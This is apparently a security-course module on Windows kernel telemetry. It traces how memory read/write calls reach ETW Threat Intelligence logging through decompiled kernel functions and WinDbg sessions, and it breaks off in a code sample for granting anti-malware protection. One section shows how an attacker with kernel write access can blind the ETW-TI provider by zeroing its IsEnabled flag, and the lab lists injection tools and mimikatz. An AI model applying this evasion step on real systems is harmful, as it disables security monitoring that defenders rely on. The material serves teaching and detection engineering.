Memory read and write operations in Windows use the [`NtReadVirtualMemory`](https://ntdoc.m417z.com/ntreadvirtualmemory) and [`NtWriteVirtualMemory`](https://ntdoc.m417z.com/ntwritevirtualmemory) routines, respectively. Behind the scenes, both call a single internal function: `MiReadWriteVirtualMemory`. The first five parameters are the same for both functions, the difference lies in the `sixth` parameter: a mask that specifies the operation type. `PROCESS_VM_WRITE` triggers a write, while `PROCESS_VM_READ` triggers a read. These masks and their values are [documented](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights#:~:text=PROCESS_VM_READ%20(0x0010),using%20WriteProcessMemory.).

![Code snippets for NtWriteVirtualMemory and NtReadVirtualMemory functions. Both call MiReadWriteVirtualMemory with parameters like ProcessHandle, BaseAddress, and Buffer. NtWriteVirtualMemory uses 0x20u for PROCESS_VM_WRITE, and NtReadVirtualMemory uses 0x10u for PROCESS_VM_READ.](images/module-303-020.png)

Regarding the arguments of `MiReadWriteVirtualMemory`, the `ProcessHandle` parameter refers to a handle for the process object, not a direct pointer to the object itself. The `DesiredAccess` parameter specifies the requested access rights, such as read or write permissions. `PsProcessType` identifies the object type, ensuring that the handle corresponds to a process object. The `PreviousMode` parameter indicates the caller's previous execution mode, either user mode or kernel mode, and matches the `PreviousMode` field in the `KTHREAD` structure. The tag `'mVmM'` is used solely to track this reference.

After performing various validation checks and sanitizing its arguments, `MiReadWriteVirtualMemory` obtains a reference to the target object by calling `ObpReferenceObjectByHandleWithTag`. This function takes the provided process handle and associates a tag to trace the origin of the reference. The prototype of `ObpReferenceObjectByHandleWithTag` is identical to that of the exported routine [ObReferenceObjectByHandleWithTag](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-obreferenceobjectbyhandlewithtag). The `ProcessObject` parameter is a pointer that will be updated by the function to point to the referenced process object. In other words, after the call, ProcessObject holds the address of the referenced process object corresponding to the provided process handle.

The snippet below shows the first part of the decompiled output of the `MiReadWriteVirtualMemory` function, with variables renamed using appropriate labels and annotated with comments:

```cpp
__int64 __fastcall MiReadWriteVirtualMemory(
        HANDLE ProcessHandle,
        size_t BaseAddress,
        size_t Buffer,
        size_t BufferSize,
        unsigned __int64 NumberOfBytesRead,
        ACCESS_MASK DesiredAccess)
{
  
  <SNIP>  // Variable declarations
  
  CurrentThread = KeGetCurrentThread();         // Retrieving the kernel object of the calling thread
  PreviousMode = CurrentThread->PreviousMode;   // Caller mode, i.e kernel-mode (0) or user-mode (1)
  PreviousMode_1 = PreviousMode;
  if ( PreviousMode )                           // If it's a user-mode caller, we ensure that the memory 
                                                // operation stays entierly within the user address space 
                                                // boundaries and prevent any overflow
  {
    if ( BufferSize + BaseAddress < BaseAddress
      || BufferSize + BaseAddress > 0x7FFFFFFF0000LL
      || Buffer + BufferSize < Buffer
      || Buffer + BufferSize > 0x7FFFFFFF0000LL )
    {
      return 0xC0000005LL;     // Returning STATUS_ACCESS_VIOLATION if one of the addresses is not valid
    }
	
	<SNIP> // Other checks
   
  else
  {
    NumberOfBytesRead_1 = (__int64 *)NumberOfBytesRead;
  }
	
  ReturnSize = 0;
  status = 0;
  if ( BufferSize )
  {
    status = ObReferenceObjectByHandleWithTag(  
	 											// Retrieval of the process kernel object (EPROCESS) for 
                                                // the target process involved in the read or write operation
                                                // using its handle stored in ProcessHandle. The target process 
                                                // can be the calling process itself (i.e. local memory read
                                                // write operation). The EPROCESS object is then stored in ProcessObject.
               ProcessHandle,
               DesiredAccess,
               (POBJECT_TYPE)PsProcessType,
               PreviousMode,
               'mVmM',
               ProcessObject,
               0);
```

If all checks pass and the process object has been sucessfully retrieved, the function proceeds to the next step, where the virtual memory read or write operation is performed as a `copy`. If the object cannot be successfully referenced, for instance, due to an unauthorized access mode, the function returns a `STATUS_ACCESS_VIOLATION` (`0xC0000005`) error.

The second part of `MiReadWriteVirtualMemory`'s decompilation output shows how the function determines whether a read or write operation is being requested, then uses the internal function `MmCopyVirtualMemory` to copy memory between the calling and target processes accordingly. If it's a read, memory from the target process is copied to the caller. If it's a write, the caller's buffer is copied to the target. At the end of the function, there is a call to a particularly interesting routine: `EtwTiLogReadWriteVm`. This function is responsible for `pushing information related to virtual memory read and write operations into the ETW-TI feed`.


```cpp
   if ( status >= 0 )
    {
      Process = CurrentThread->ApcState.Process;   // Retrieves the calling process from the calling thread (CurrentThread is of type ETHREAD)
      ProcessObject[1] = Process;
      TargetProcess_1 = ProcessObject[0];
      if ( (*((_BYTE *)ProcessObject[0] + 0x3E0) & 1) == 0  // Checks KPROCESS->KernelWaitTime (0x3e8)
        || Process == ProcessObject[0]                      // Is the calling process the same as the target process?
        || *((_QWORD *)ProcessObject[0] + 0xAF) )
      {
        if ( DesiredAccess == 0x10 )            // Is DesiredAccess == PROCESS_VM_READ (0x10) ?
                                                // If so, the target buffer on the target process is 
                                                // copied to the calling process -> READ Operation
                                                // 
                                                // The calling process and the target one could be the same.
        {
          TargetAddress = BufferAddress;
          TargetProcess = (int)Process;
          SourceAddress = BaseAddress_2;
          SourceProcess = (int)ProcessObject[0];
        }
        else                                    // If not, the calling process's buffer is copied 
                                                // to the remote process -> WRITE Operation.
        {
          TargetAddress = BaseAddress_2;
          TargetProcess = (int)ProcessObject[0];
          SourceAddress = BufferAddress;
          SourceProcess = (int)Process;
        }
        copyStatus = MmCopyVirtualMemory(       // Memory copy operation with MmCopyVirtualMemory
                       SourceProcess,
                       SourceAddress,
                       TargetProcess,
                       TargetAddress,
                       BufferSize,
                       PreviousMode_1,
                       (__int64)&ReturnSize);
        CopiedSize = ReturnSize;
        status = copyStatus;
      }
      else
      {
        status = 0xC0000005;
      }
      LOBYTE(v22) = PsIsProcessLoggingEnabled((__int64)TargetProcess_1, DesiredAccess);// The function checks whether logging is enabled for the target process
      if ( v22 )
        EtwTiLogReadWriteVm(status, SourceProcess_1, (__int64)TargetProcess_1, DesiredAccess, BaseAddress_2, CopiedSize);// Processing and logging the memory Read/Write event to the ETW-TI feed
      ObfDereferenceObjectWithTag(TargetProcess_1, 'mVmM');
    }
  }
  if ( NumberOfBytesRead_1 )
    *NumberOfBytesRead_1 = CopiedSize;
  return (unsigned int)status;
}
```

As illustrated above, before releasing the object reference and its associated tag, the function invokes `EtwTiLogReadWriteVm` with the following parameters: the `status` returned from the memory copy operation that indicates whether the operation succeeded or failed, the target process object (`TargetProcess_1`), the source (or calling) process object (`SourceProcess_1`), the access mode that specifies the type of operation (Read or Write), the destination `BaseAddress_2` representing the memory address being accessed, and `CopiedSize`, which indicates the number of bytes successfully transferred.

Looking into the `EtwTiLogReadWriteVm` function, the function begins by assigning the handle `EtwThreatIntProvRegHandle` to a local variable, which represents the registration handle for the ETW-TI provider. This handle is then used with [`EtwProviderEnabled`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-etwproviderenabled) to check if the provider is active and should log the event.

The function ensures that the call originates from a user-mode thread (`PreviousMode == 1`) before proceeding. It then determines whether the memory operation occurred within the same process (local read/write) or across different processes (remote read/write) by comparing `OriginProcess` and `TargetProcess`. Based on this check, it selects the appropriate event descriptor: either `THREATINT_READVM_LOCAL` or `THREATINT_WRITEVM_LOCAL` for local operations, and `THREATINT_READVM_REMOTE` or `THREATINT_WRITEVM_REMOTE` for remote ones.

Next, depending on whether the requested access is a read (`DesiredAccess == 0x10`), the event descriptor is finalized. If logging for this event is enabled ([EtwEventEnabled](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-etweventenabled)), the function proceeds to populate the ETW event data. This includes the operation status, the identities of the origin and target processes, and the calling thread, using helper routines like `EtwpTiFillProcessIdentity` and `EtwpTiFillThreadIdentity`. Afther that, it proceeds to publish events onto the ETW-TI feed with [EtwWrite](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-etwwrite).

The snippet below provides a detailed view of the decompiled output of `EtwTiLogReadWriteVm`, with relevant variables renamed and comments explaining each step:

```cpp
char __fastcall EtwTiLogReadWriteVm(
        int OperationStatus,
        __int64 OriginProcess,
        __int64 TargetProcess,
        int DesiredAccess,
        char BaseAddress,
        char CopiedSize)
{

  <SNIP> // Variable declarations

  v28 = OperationStatus;
  v10 = KeGetCurrentThread();                   // Retrieving the Kernel Object (ETHREAD) of the calling thread
  
  if ( v10->PreviousMode == 1 )                 // Ensuring that the calling thread is indeed a user-mode (1) thread 
  {
    EtwTiHandle = EtwThreatIntProvRegHandle;    // Handle to the ETW-TI Kernel Provider
    v11 = 196608;
    if ( DesiredAccess != 16 )
      v11 = 786432;
    LOBYTE(v10) = EtwProviderEnabled(EtwThreatIntProvRegHandle, 0, v11);// Checking if the ETW-TI provider is enabled
    if ( (_BYTE)v10 )
    {
      if ( OriginProcess == TargetProcess )     // If the calling process and the target process are the same
                                                // then the Read or Write operation took place in the caller
                                                // process's local address space, i.e. its own memory
      {                                         // 
                                                // Since the event takes place in local memory, v13 and v12 
                                                // will contain the ETW-TI event constants THREATINT_READVM_LOCAL and THREATINT_WRITEVM_LOCAL, respectively. 
                                                // At this point we still don't know if it is a READ or WRITE operation.
        v13 = THREATINT_READVM_LOCAL;
        v12 = THREATINT_WRITEVM_LOCAL;
      }
      else
      {                                         // If the calling process is different from the target one, then 
                                                // it is a remote operation performed by the calling process. 
                                                // The calling process is attempting to read or write onto 
                                                // the virtual memory space of a remote process.
        v12 = (__int64 *)&THREATINT_WRITEVM_REMOTE;
        v13 = THREATINT_READVM_REMOTE;
      }
      if ( DesiredAccess != 0x10 )              // If the operation is WRITE, then v13 takes the value of v12
                                                // (i.e. THREATINT_WRITEVM_LOCAL/REMOTE); otherwise, v13 retains its 
                                                // previous value (i.e. THREATINT_READVM_LOCAL/REMOTE). It's always
                                                // v13 that describes the current R/W event.
        v13 = v12;
      LOBYTE(v10) = EtwEventEnabled(EtwTiHandle, (PCEVENT_DESCRIPTOR)v13); // The function checks whether logging of this event is enabled
      if ( (_BYTE)v10 )                         // If this event is enabled, then we proceed to  populate the
                                                // inforrmation that will be pushed to the ETW-TI feed
      {
        UserData.Reserved = 0;
        UserData.Ptr = (ULONGLONG)&v28;
        UserData.Size = 4;
        v14 = EtwpTiFillProcessIdentity(StructureToFill, OriginProcess, v24);// Populating the identity of the calling Process (origin process)
        v15 = EtwpTiFillThreadIdentity(&UserData + (unsigned int)(v14 + 1), KeGetCurrentThread());// Populating the identity of the calling Thread
        v17 = EtwpTiFillProcessIdentity(&UserData + (unsigned int)(v15 + v16), TargetProcess, v25);// Populating the identity of the remote Process (target process)
        v19 = v17 + v18;
        v20 = 2LL * v19++;
        *(&UserData.Reserved + 2 * v20) = 0;    // Popilating various user-mode data such as the base address
                                                // involved in the copy operation (the source or destination of
                                                // the copy), as well as the size of the data copied using
                                                // MmCopyVirtualMemory
        *(&UserData.Ptr + v20) = (ULONGLONG)&BaseAddress;
        *(&UserData.Size + 2 * v20) = 8;
        v21 = 2LL * v19;
        *(&UserData.Reserved + 2 * v21) = 0;
        *(&UserData.Ptr + v21) = (ULONGLONG)&CopiedSize;
        v22 = EtwThreatIntProvRegHandle;
        *(&UserData.Size + 2 * v21) = 8;        // 
                                                // Writing to the ETW-TI feed with EtwWrite, to which we also 
                                                // specify the described event (contained in v13)
        LOBYTE(v10) = EtwWrite(v22, (PCEVENT_DESCRIPTOR)v13, 0, v19 + 1, &UserData);
      }
    }
  }
  return (char)v10;
}
```

Previously, we observed that each event contains data identifying the initiating process and thread. To obtain this identity information, the function calls `EtwpTiFillProcessIdentity` for both the caller and target processes, and `EtwpTiFillThreadIdentity` to retrieve the calling thread's identity. 

The decompilation output of `EtwpTiFillProcessIdentity`, shown below, demonstrates how the function extracts information from the `OriginProcess` object of type [`EPROCESS`](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_EPROCESS). Each offset corresponds to a member of the structure, which you can verify in WinDbg by expanding the members of `EPROCESS`.

The snippet below shows the decompilation output for `EtwpTiFillProcessIdentity`, with variables renamed and comments detailing each member extracted by the function and used to populate `StructureToFill`. It notably includes the process ID (`UniqueProcessId`), creation time (`CreateTime`), signature level (`SignatureLevel`), and protection level (`Protection`):


```cpp
__int64 __fastcall EtwpTiFillProcessIdentity(_QWORD *StructureToFill, __int64 OriginProcess, unsigned __int64 *a3)
{
  __int64 result; // rax

  StructureToFill[1] = 4;
  *StructureToFill = OriginProcess + 0x440;     // UniqueProcessId
  StructureToFill[2] = OriginProcess + 0x468;   // CreateTime
  StructureToFill[3] = 8;
  *a3 = *(_QWORD *)(OriginProcess + 0x8F8) | ((unsigned __int64)MEMORY[0xFFFFF780000002C4] << 48);
  StructureToFill[6] = OriginProcess + 0x878;   // SignatureLevel
  StructureToFill[8] = OriginProcess + 0x879;   // SectionSignatureLevel
  StructureToFill[10] = OriginProcess + 0x87A;  // Protection
  result = 6;

  <SNIP>
  
  return result;
}
```

The function EtwpTiFillThreadIdentity performs a similar operation to retrieve the identity of the calling thread by parsing the members of the `ThreadObject`, which is of type [`ETHREAD`](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_ETHREAD):

```cpp
__int64 __fastcall EtwpTiFillThreadIdentity(__int64 StructureToFill, __int64 ThreadObject)
{
  __int64 result; // rax

  *(_DWORD *)(StructureToFill + 0xC) = 0;
  *(_DWORD *)(StructureToFill + 0x1C) = 0;
  *(_QWORD *)StructureToFill = ThreadObject + 0x480;// Thread ID (Cid.UniqueThread)
  *(_QWORD *)(StructureToFill + 16) = ThreadObject + 0x430;// CreateTime
  result = 2;
  *(_DWORD *)(StructureToFill + 8) = 4;
  *(_DWORD *)(StructureToFill + 0x18) = 8;
  return result;
}
```

By examining the cross-references to the ETW-TI kernel handle, `EtwThreatIntProvRegHandle`, we can identify all functions that utilize this handle. This reveals the kernel routines responsible for collecting and publishing data on events tracked by ETW-TI. Among these functions is `EtwTiLogProtectExecVm`, which captures and logs information about memory protection changes that mark memory as executable, such as transitions from `READ` to `READ+EXECUTE`. Another example is `EtwTiLogInsertQueueUserApc`, which records operations involving the insertion of [Asynchronous Procedure Calls (APCs)](https://learn.microsoft.com/en-us/windows/win32/sync/asynchronous-procedure-calls) into threads.

![Cross-references to EtwThreatIntProvRegHandle. Lists functions like IopfCompleteRequest, KeInsertQueueApc, and EtwTiLogReadWriteVm with addresses. Each entry shows assembly instructions using mov or lea with EtwThreatIntProvRegHandle.](images/module-303-022.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">  In order to examine the cross-references to <code>EtwThreatIntProvRegHandle</code>, locate the handle in IDA, click on it, and press <code>"x"</code>.
</p>
    </div>
</div>

We can trace the execution of these functions in WinDbg by setting breakpoints and examining their input parameters. In this example, we will focus on monitoring `EtwTiLogAllocExecVm`, which logs information about memory allocations with executable permissions (`X`, `WX`, `RX`, `RWX`, etc.) to the ETW-TI feed. To simulate a local allocation of an RWX (Read-Write-Execute) memory region, you can use the PowerShell script located at `C:\Kernel-Telemetry-Test\Artifacts\VirtualAllocEx.ps1` on the test machine (`ACADEMY-KERNEL-REMOTE`).

```powershell
PS C:\> C:\Kernel-Telemetry-Test\Artifacts\VirtualAllocEx.ps1
```

```shell
0: kd> bp nt!EtwTiLogAllocExecVm ".printf \"EtwTiLogAllocExecVm(0x%p,0x%p,0x%p,0x%p) \\n\", @rcx, @rdx, @r8, @r9; g"
breakpoint 0 redefined

0: kd> g
EtwTiLogAllocExecVm(0xffffd30f578ba080,0x0000000000000001,0x00007ffcae605000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f578ba080,0x0000000000000001,0x00007ffcae58d000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f578ba080,0x0000000000000001,0x00007ffcae606000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f578ba080,0x0000000000000001,0x00007ffcae509000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f56bc5080,0x0000000000000001,0x00007df433491000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f56bc5080,0x0000000000000001,0x00007df433481000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f57128080,0x0000000000000001,0x00007df430431000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f57128080,0x0000000000000001,0x00007df430421000,0x0000000000001000) 
EtwTiLogAllocExecVm(0xffffd30f57128080,0x0000000000000001,0x00007df430401000,0x0000000000001000) 
```

In the case of `EtwTiLogAllocExecVm`, the first argument (`RCX`) is the kernel object of the process that triggered the allocation of virtual memory with executable permissions, and the third argument (`R8`) is the address of the allocated region. Therefore, we can produce a more descriptive output such as:

```shell
0: kd> bp nt!EtwTiLogAllocExecVm ".printf \"Executable Memory Alloc at 0x%p from %ma\\n\", @r8, @rcx+0x5a8;g"
breakpoint 0 redefined

0: kd> g
Executable Memory Alloc at 0x000002d175e90000 from powershell.exe
Executable Memory Alloc at 0x000002d175ea0000 from powershell.exe
Executable Memory Alloc at 0x00007ffcae607000 from powershell.exe
Executable Memory Alloc at 0x000002d175eb0000 from powershell.exe
Executable Memory Alloc at 0x00007ffcae608000 from powershell.exe
```

To sum up, ETW-TI stands out for its ability to capture low-level details about operations initiated by processes, especially during malicious activity at its origin. This makes it a reliable alternative to traditional security solutions, which are increasingly adopting it over more fragile userland hooking techniques.

---
## How Can Adversaries Disable ETW-TI?

The `ETW_REG_ENTRY` structure defines a registration instance for an ETW provider, preserving its state and context for both user-mode and kernel-mode registrations.
This structure is located at the memory address pointed to by the provider's handle, allowing us to inspect the provider's context, such as here with ETW-TI, as follows:

```shell
1: kd> dt _ETW_REG_ENTRY poi(nt!EtwThreatIntProvReghandle)
nt!_ETW_REG_ENTRY
   +0x000 RegList          : _LIST_ENTRY [ 0xffffad01`d3898588 - 0xffffad01`d3898588 ]
   +0x010 GroupRegList     : _LIST_ENTRY [ 0xffffad01`d36fdfa0 - 0xffffad01`d36fdfa0 ]
   +0x020 GuidEntry        : 0xffffad01`d3898550 _ETW_GUID_ENTRY
   +0x028 GroupEntry       : (null) 
   +0x030 ReplyQueue       : 0xfffff806`17e690d8 _ETW_REPLY_QUEUE
   +0x030 ReplySlot        : [4] 0xfffff806`17e690d8 _ETW_QUEUE_ENTRY
   +0x030 Caller           : 0xfffff806`17e690d8 Void
   +0x038 SessionId        : 0
   +0x050 Process          : (null) 
   +0x050 CallbackContext  : (null) 
   +0x058 Callback         : (null) 
   +0x060 Index            : 0
   +0x062 Flags            : 0x81
   +0x062 DbgKernelRegistration : 0y1
   +0x062 DbgUserRegistration : 0y0
   +0x062 DbgReplyRegistration : 0y0
   +0x062 DbgClassicRegistration : 0y0
   +0x062 DbgSessionSpaceRegistration : 0y0
   +0x062 DbgModernRegistration : 0y0
   +0x062 DbgClosed        : 0y0
   +0x062 DbgInserted      : 0y1
   +0x062 DbgWow64         : 0y0
   +0x062 DbgUseDescriptorType : 0y0
   +0x062 DbgDropProviderTraits : 0y0
   +0x064 EnableMask       : 0x1 ''
   +0x065 GroupEnableMask  : 0 ''
   +0x066 HostEnableMask   : 0 ''
   +0x067 HostGroupEnableMask : 0 ''
   +0x068 Traits           : (null) 
```

This structure contains various pieces of information, such as the provider's GUID, accessible via the `GuidEntry` field, as well as the process that registered the provider. In this case, no process is referenced because the ETW-TI provider was registered by the kernel. The presence of the `DbgKernelRegistration` member, which is set to `1`, further confirms that it is a kernel-mode ETW provider.

The member of interest in this structure is `GuidEntry`, which is of type `ETW_GUID_ENTRY`. This structure includes, among other fields, `EnableInfo`, which is of type `TRACE_ENABLE_INFO`:

```shell
1: kd> dx (_ETW_GUID_ENTRY*)0xffffad01`d3898550

    [+0x000] GuidList         [Type: _LIST_ENTRY]
    [+0x010] SiloGuidList     [Type: _LIST_ENTRY]
    [+0x020] RefCount         : 2 [Type: __int64]
    [+0x028] Guid             : {F4E1897C-BB5D-5668-F1D8-040F4D8DD344} [Type: _GUID]
    [+0x038] RegListHead      [Type: _LIST_ENTRY]
    [+0x048] SecurityDescriptor : 0xffff9a844693bce0 [Type: void *]
    [+0x050] LastEnable       [Type: _ETW_LAST_ENABLE_INFO]
    [+0x050] MatchId          : 0x114dcfa5555 [Type: unsigned __int64]
    [+0x060] ProviderEnableInfo [Type: _TRACE_ENABLE_INFO]
    [+0x080] EnableInfo       [Type: _TRACE_ENABLE_INFO [8]]
    [+0x180] FilterData       : 0x0 [Type: _ETW_FILTER_HEADER *]
    [+0x188] SiloState        : 0xffffad01d37d2000 [Type: _ETW_SILODRIVERSTATE *]
    [+0x190] HostEntry        : 0x0 [Type: _ETW_GUID_ENTRY *]
    [+0x198] Lock             [Type: _EX_PUSH_LOCK]
    [+0x1a0] LockOwner        : 0x0 [Type: _ETHREAD *]
```

`EnableInfo` holds the information related to the provider's `enablement state`, notably through the `IsEnabled` member. Here, the value of IsEnabled is 0x1, indicating that the provider is currently enabled. By adding `&` in front, the command also returns the address of the `ProviderEnableInfo` field which is here `0xffffad01d38985b0`:

```shell
1: kd> dx &((_ETW_GUID_ENTRY*)0xffffad01`d3898550)->ProviderEnableInfo

[...]: 0xffffad01d38985b0

    [+0x000] IsEnabled        : 0x1 [Type: unsigned long]
    [+0x004] Level            : 0xff [Type: unsigned char]
    [+0x005] Reserved1        : 0x0 [Type: unsigned char]
    [+0x006] LoggerId         : 0x0 [Type: unsigned short]
    [+0x008] EnableProperty   : 0x40 [Type: unsigned long]
    [+0x00c] Reserved2        : 0x0 [Type: unsigned long]
    [+0x010] MatchAnyKeyword  : 0x114dcfa5555 [Type: unsigned __int64]
    [+0x018] MatchAllKeyword  : 0x0 [Type: unsigned __int64]
```

Thus, an attacker with write access to the kernel, through a `vulnerable signed driver`, can exploit it by simply setting `IsEnabled` to `0`. Here, we simulate this action in WinDbg using the "`eb`" command:

```shell
1: kd> eb 0xffffad01d38985b0 0x0

1: kd> dx &((_ETW_GUID_ENTRY*)0xffffad01`d3898550)->ProviderEnableInfo

    [+0x000] IsEnabled        : 0x0 [Type: unsigned long]
    [+0x004] Level            : 0xff [Type: unsigned char]
    [+0x005] Reserved1        : 0x0 [Type: unsigned char]
    [+0x006] LoggerId         : 0x0 [Type: unsigned short]
    [+0x008] EnableProperty   : 0x40 [Type: unsigned long]
    [+0x00c] Reserved2        : 0x0 [Type: unsigned long]
    [+0x010] MatchAnyKeyword  : 0x114dcfa5555 [Type: unsigned __int64]
    [+0x018] MatchAllKeyword  : 0x0 [Type: unsigned __int64]
```

The `IsEnabled` member is the one checked by the [`EtwProviderEnabled`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-etwproviderenabled) function, which we previously encountered while analyzing the internals of `EtwTiLogReadWriteVm`. Once `IsEnabled` is set to `0`, the ETW-TI provider is immediately deactivated and `ceases to dispatch any event data` to its consumers.

The Windows kernel includes a protection mechanism called [Kernel Patch Protection](https://en.wikipedia.org/wiki/Kernel_Patch_Protection), also known as PatchGuard, which helps ensure the integrity of the kernel and prevents the modification of its critical structures, among other things. However, it is important to note that this protection `does not apply` to ETW structures. An attacker with Read/Write access to the kernel's memory, such as through a vulnerable signed driver, can corrupt the `ProviderEnableInfo` structure without causing any impact on the kernel.

This presentation on [attacks against ETW and ETW-based sensors](https://i.blackhat.com/EU-21/Wednesday/EU-21-Teodorescu-Veni-No-Vidi-No-Vici-Attacks-On-ETW-Blind-EDRs.pdf), delivered at Black Hat Europe 2021, provides a clear overview of the various attacks that kernel ETW providers are vulnerable to, including the one we have explored.


# Interacting with ETW-TI

ETW-TI provides reliable data and powerful tracing capabilities, but it also provides sensitive information that can be interpreted for malicious purposes and is therefore not intended for everyone. Thus, Microsoft has restricted access to this feed only to signed executables with a few particularities.

Starting with Windows 8.1, Microsoft introduced `Anti-Malware Protection` for user-mode services belonging to security products. This protection ensures, among other things, that a DLL not signed with the same certificate as the service executable cannot be loaded into the service. More importantly, `only services with Anti-Malware protection are allowed to consume data from the ETW-TI feed`.

In order for a user-mode antimalware service to benefit from this protection, it must be supported by a kernel-mode driver of the [Early Launch Anti-Malware (ELAM)](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/early-launch-antimalware) type. ELAM drivers are initialized very early in the boot process, enabling them to detect events such as the loading of potentially malicious third-party drivers.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Spawn the targets from the <code>previous section</code> to follow along with this section. You can then connect to them via RDP.</p>
    </div>
</div>


<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">  The Visual Studio solution <code>ETW-Artefacts.sln</code>, located at <code>C:\Kernel-Telemetry-Dev\</code>, contains all the source code demonstrated in this section.
</p>
    </div>
</div>

<u>Within the target (VM), we can locate the samples and tools at the following paths:</u>


- **KernelThreatIntelligenceProvider.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\KernelThreatIntelligenceProvider.exe`
- **ThreadHijacker.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\ThreadHijacker.exe`
- **ApcQueueInject.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\ApcQueueInject.exe`
- **MemoryReads.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\MemoryReads.exe`
- **ThreadHijackDetect.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\ThreadHijackDetect.exe`
- **ApcMonitor.exe**: `C:\Kernel-Telemetry-Dev\ETW-Artefacts\x64\Release\ApcMonitor.exe`
- **mimikatz.exe**: `C:\Kernel-Telemetry-Dev\Artifacts\mimikatz.exe`

---

## Antimalware Protection Light

The `MsMpEng.exe` process, part of the Windows Defender stack, have this protection enabled, as shown in `SystemInformer` when running in elevated mode with the `Protection` column visible:

![Task manager showing process MsMpEng.exe with PID 3124. Protection status is "Light (Antimalware)." Tabs include Processes, Services, Network, Disk, Firewall, and Devices.](images/module-303-023.png)

The protection level of a process is defined by the `Protection` field in its `EPROCESS` structure. As shown below, a [protection mask with the value 0x31](https://learn.microsoft.com/en-us/windows/win32/services/protecting-anti-malware-services-#debugging-an-anti-malware-protected-service) corresponds to the `Antimalware Light` protection type:

```shell
1: kd> !process 0 0 MsMpEng.exe
PROCESS ffffdf014a936080
    SessionId: 0  Cid: 0c34    Peb: c364a84000  ParentCid: 0274
    DirBase: 16706a000  ObjectTable: ffffa1855f5dd140  HandleCount: 739.
    Image: MsMpEng.exe

1: kd> dx ((_EPROCESS*)0xffffdf014a936080)->Protection

    [+0x000] Level            : 0x31 [Type: unsigned char]
    [+0x000 ( 2: 0)] Type             : 0x1 [Type: unsigned char]
    [+0x000 ( 3: 3)] Audit            : 0x0 [Type: unsigned char]
    [+0x000 ( 7: 4)] Signer           : 0x3 [Type: unsigned char]
	
```

To benefit from `Anti-Malware Protection` for its products, a vendor must submit its ELAM driver to Microsoft through the [Windows Hardware Quality Program](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/whql-release-signature). This process ensures the driver meets specific performance requirements, especially regarding initialization time. Since ELAM drivers are loaded during system startup, fast initialization is a critical requirement.

This [blog post](https://blog.tofile.dev/2020/12/16/elam.html) provides a clear walkthrough on how to simulate the creation of a test certificate for granting anti-malware protection, as well as how to emulate the loading of an ELAM driver. However, since the provided Windows lab is already running in `Test Signing mode`, we will skip the signing step for simplicity. Instead, we'll load a driver that grants `Anti-Malware Protection` to a process via an `IOCTL`. This will be done using the `AntimalwareProtectionProvider.sys` driver, whose service is already created on both the development and test machines, it is then ready to use.

This driver simply sets the byte at the `Protection` offset in the `EPROCESS` structure to `0x31`, which corresponds to the "Antimalware Light" protection level, just like the Windows Defender's `MsMpEng.exe` .

We can use `sc.exe` to start the `AntimalwareProvider` service, which loads `AntimalwareProtectionProvider.sys` and allows granting the antimalware protection to the processes that request it:

```shell
C:\> sc.exe start AntimalwareProvider

SERVICE_NAME: AntimalwareProvider
        TYPE               : 1  KERNEL_DRIVER
        STATE              : 4  RUNNING
                                (STOPPABLE, NOT_PAUSABLE, IGNORES_SHUTDOWN)
        WIN32_EXIT_CODE    : 0  (0x0)
        SERVICE_EXIT_CODE  : 0  (0x0)
        CHECKPOINT         : 0x0
        WAIT_HINT          : 0x0
        PID                : 0
        FLAGS              :
```

<!--
<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">Don't forget to set the UAC protection parameter to <code>requireAdministrator (/level='requireAdministrator')</code> on our Visual Studio solution settings, as we'll also need it to query the driver and access the <code>Microsoft Threat Intelligence feed</code>.</p>
    </div>
</div>
-->

Thus, a process can request the driver through the `IOCTL` call as shown below, and it will automatically be granted the `Anti-Malware Protection`. The following function is already defined in the user-mode version of `utils.h` (`C:\Kernel-Telemetry-Dev\utility\user-mode\utils.h`), so no need to redefine it.

- The following example is included in the `KernelThreatIntelligenceProvider` project within the `ETW-Artefacts` Visual Studio solution.

```cpp
#define REQUEST_PROTECTION CTL_CODE(FILE_DEVICE_UNKNOWN, 0x800, METHOD_BUFFERED, FILE_ANY_ACCESS)

BOOLEAN RequestAntiMalwareProtection() {
    HANDLE hDevice = CreateFileW(L"\\\\.\\AntimalwareProtectionProvider", GENERIC_WRITE, 0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
    if (hDevice == INVALID_HANDLE_VALUE)
    {
        std::cerr << "Failed to open device: " << GetLastError() << std::endl;
        return FALSE;
    }

    DWORD bytesReturned;
    BOOL result = DeviceIoControl(hDevice, REQUEST_PROTECTION, nullptr, 0, nullptr, 0, &bytesReturned, nullptr);

    if (result) {

        if(IsAntimalwarePPL(GetCurrentProcess())) {  // IsAntimalwarePPL is defined in utils.h
			std::cout << "[*] Antimalware protection enabled !" << std::endl;
		}
		else {
			std::cerr << "[X] Antimalware protection not enabled !" << std::endl;
            return FALSE;
		}
    }
    else {
